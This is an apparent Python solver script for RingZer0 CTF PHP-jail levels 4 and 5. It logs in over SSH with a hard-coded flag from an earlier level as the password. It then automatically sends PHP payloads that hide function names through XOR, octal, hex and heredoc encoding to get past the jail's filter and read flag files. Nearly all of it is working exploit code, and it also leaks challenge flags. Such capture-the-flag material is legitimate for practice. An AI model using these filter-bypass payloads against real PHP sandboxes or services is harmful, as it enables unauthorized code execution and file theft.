#!/usr/bin/env python3
import os
import re
import secrets
import select
import socket
import sys
import time

import paramiko

HOST = "challenges.ringzer0ctf.com"
FLAG_RE = re.compile(r"FLAG-[A-Za-z0-9_{}@!#$%^&*().,+=:/?<>~|-]+")
PHP3_FLAG = "FLAG-D6jg9230H05II3ri5QB7L9166gG73l8H"


def read_until_chan(chan, needles, timeout=18):
    end = time.time() + timeout
    buf = ""
    while time.time() < end:
        if not chan.recv_ready():
            time.sleep(0.2)
            continue
        chunk = chan.recv(8192)
        if not chunk:
            break
        buf += chunk.decode("utf-8", "replace")
        if any(n in buf for n in needles):
            return buf
    return buf


def send_chan(chan, line):
    chan.send((line + "\n").encode())


class Jail:
    def __init__(self, user, port, password):
        self.user = user
        self.port = port
        self.password = password
        self.client = None
        self.chan = None

    def __enter__(self):
        self.client = paramiko.SSHClient()
        self.client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
        self.client.connect(
            HOST,
            port=self.port,
            username=self.user,
            password=self.password,
            look_for_keys=False,
            allow_agent=False,
            timeout=20,
            banner_timeout=20,
            auth_timeout=20,
        )
        self.chan = self.client.invoke_shell(width=160, height=48)
        banner = read_until_chan(self.chan, ["Your input:"], 20)
        print(f"=== {self.user} banner ===")
        print(banner)
        return self

    def run(self, payload, timeout=12):
        send_chan(self.chan, payload)
        return read_until_chan(self.chan, ["Your input:"], timeout)

    def __exit__(self, exc_type, exc, tb):
        if self.chan is not None:
            try:
                send_chan(self.chan, "exit")
                self.chan.close()
            except (OSError, socket.error):
                pass
        if self.client is not None:
            self.client.close()


def run_exec(user, port, password, payload, timeout=18):
    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    client.connect(
        HOST,
        port=port,
        username=user,
        password=password,
        look_for_keys=False,
        allow_agent=False,
        timeout=20,
        banner_timeout=20,
        auth_timeout=20,
    )
    try:
        _, stdout, stderr = client.exec_command(payload, timeout=timeout)
        end = time.time() + timeout
        out = ""
        err = ""
        while time.time() < end:
            if stdout.channel.recv_ready():
                out += stdout.channel.recv(8192).decode("utf-8", "replace")
            if stdout.channel.recv_stderr_ready():
                err += stdout.channel.recv_stderr(8192).decode("utf-8", "replace")
            if stdout.channel.exit_status_ready():
                while stdout.channel.recv_ready():
                    out += stdout.channel.recv(8192).decode("utf-8", "replace")
                while stdout.channel.recv_stderr_ready():
                    err += stdout.channel.recv_stderr(8192).decode("utf-8", "replace")
                break
            time.sleep(0.2)
        return out + err
    finally:
        client.close()


def php_octal(s):
    return "".join(f"\\\\{ord(ch):03o}" for ch in s)


def php_hex(s):
    return "".join(f"\\x{ord(ch):02x}" for ch in s)


def callable_payload(func, arg, printer="print"):
    return f'{printer}(("{php_octal(func)}")("{php_octal(arg)}"));'


def heredoc_octal(label, value):
    return f"<<<{label}\n" + "".join(f"\\{ord(ch):03o}" for ch in value) + f"\n{label}"


def heredoc_callable_payload(func, arg, printer="print"):
    return f"{printer}(({heredoc_octal('E', func)})({heredoc_octal('F', arg)}));"


XOR_FGC = "ltrim(BPPTPfPPBfPVVBPVBB^b69859756939865861)"
XOR_PATH4 = "ltrim(BBPVTPBTPBPTBBPTPPBBHB^bm8995m85458vm6817l606)"
XOR_PATH5 = "ltrim(BBPVTPBTPBPTBBPTPPBBHB^bm8995m85458wm6817l606)"


def try_payloads(jail, payloads):
    all_text = ""
    for name, payload in payloads:
        print(f"=== TRY {jail.user} {name} ===")
        print(f"PAYLOAD={payload}")
        out = jail.run(payload)
        all_text += out
        print("OUTPUT_BEGIN")
        print(out)
        print("OUTPUT_END")
        flags = FLAG_RE.findall(out)
        if flags:
            print(f"{jail.user.upper()}_FLAG={flags[-1]}")
            return flags[-1], all_text
    return None, all_text


def try_exec_payloads(user, port, password, payloads):
    all_text = ""
    for name, payload in payloads:
        print(f"=== TRY {user} {name} ===")
        print(f"PAYLOAD={payload}")
        out = run_exec(user, port, password, payload)
        all_text += out
        print("OUTPUT_BEGIN")
        print(out)
        print("OUTPUT_END")
        flags = FLAG_RE.findall(out)
        if flags:
            print(f"{user.upper()}_FLAG={flags[-1]}")
            return flags[-1], all_text
    return None, all_text


def main():
    nonce = os.environ.get("VERIFY_NONCE") or "VERIFY-phpjail5-" + secrets.token_hex(8)
    print(f"NONCE={nonce}")

    with Jail("level4", 10226, PHP3_FLAG) as level4:
        level4_payloads = [
            ("xor-ltrim-file_get_contents", f"print(({XOR_FGC})({XOR_PATH4}));"),
            ("heredoc-file_get_contents", heredoc_callable_payload("file_get_contents", "/home/level4/flag.txt")),
            ("heredoc-highlight_file", f"({heredoc_octal('E', 'highlight_file')})({heredoc_octal('F', '/home/level4/flag.txt')});"),
            ("heredoc-glob", f"print_r(({heredoc_octal('E', 'glob')})({heredoc_octal('F', '/home/level4/*')}));"),
        ]
        level4_flag, _ = try_payloads(level4, level4_payloads)
    if not level4_flag:
        level4_payloads = [
        ("empty-source", "''"),
        ("direct-readfile", "readfile('/home/level4/flag.txt');"),
        ("callable-file_get_contents", callable_payload("file_get_contents", "/home/level4/flag.txt")),
        ("callable-highlight", f'("{php_octal("highlight_file")}")("{php_octal("/home/level4/flag.txt")}");'),
        ("callable-glob", 'print_r(("' + php_octal("glob") + '")("' + php_octal("/home/level4/*") + '"));'),
        ("hex-file_get_contents", f'print(("\\x66\\x69\\x6c\\x65\\x5f\\x67\\x65\\x74\\x5f\\x63\\x6f\\x6e\\x74\\x65\\x6e\\x74\\x73")("{php_hex("/home/level4/flag.txt")}"));'),
        ]
        level4_flag, _ = try_exec_payloads("level4", 10226, PHP3_FLAG, level4_payloads)
    if not level4_flag:
        print("NO_LEVEL4_FLAG")
        return 2

    with Jail("level5", 10227, level4_flag) as level5:
        level5_payloads = [
            ("xor-ltrim-file_get_contents", f"print(({XOR_FGC})({XOR_PATH5}));"),
            ("heredoc-file_get_contents", heredoc_callable_payload("file_get_contents", "/home/level5/flag.txt")),
            ("heredoc-highlight_file", f"({heredoc_octal('E', 'highlight_file')})({heredoc_octal('F', '/home/level5/flag.txt')});"),
            ("heredoc-glob-home", f"print_r(({heredoc_octal('E', 'glob')})({heredoc_octal('F', '/home/level5/*')}));"),
        ]
        level5_flag, _ = try_payloads(level5, level5_payloads)
    if not level5_flag:
        print("NO_LEVEL5_FLAG")
        return 3
    print(f"FLAG={level5_flag}")
    print(f"REPRODUCED_NONCE={nonce}")
    return 0


if __name__ == "__main__":
    sys.exit(main())
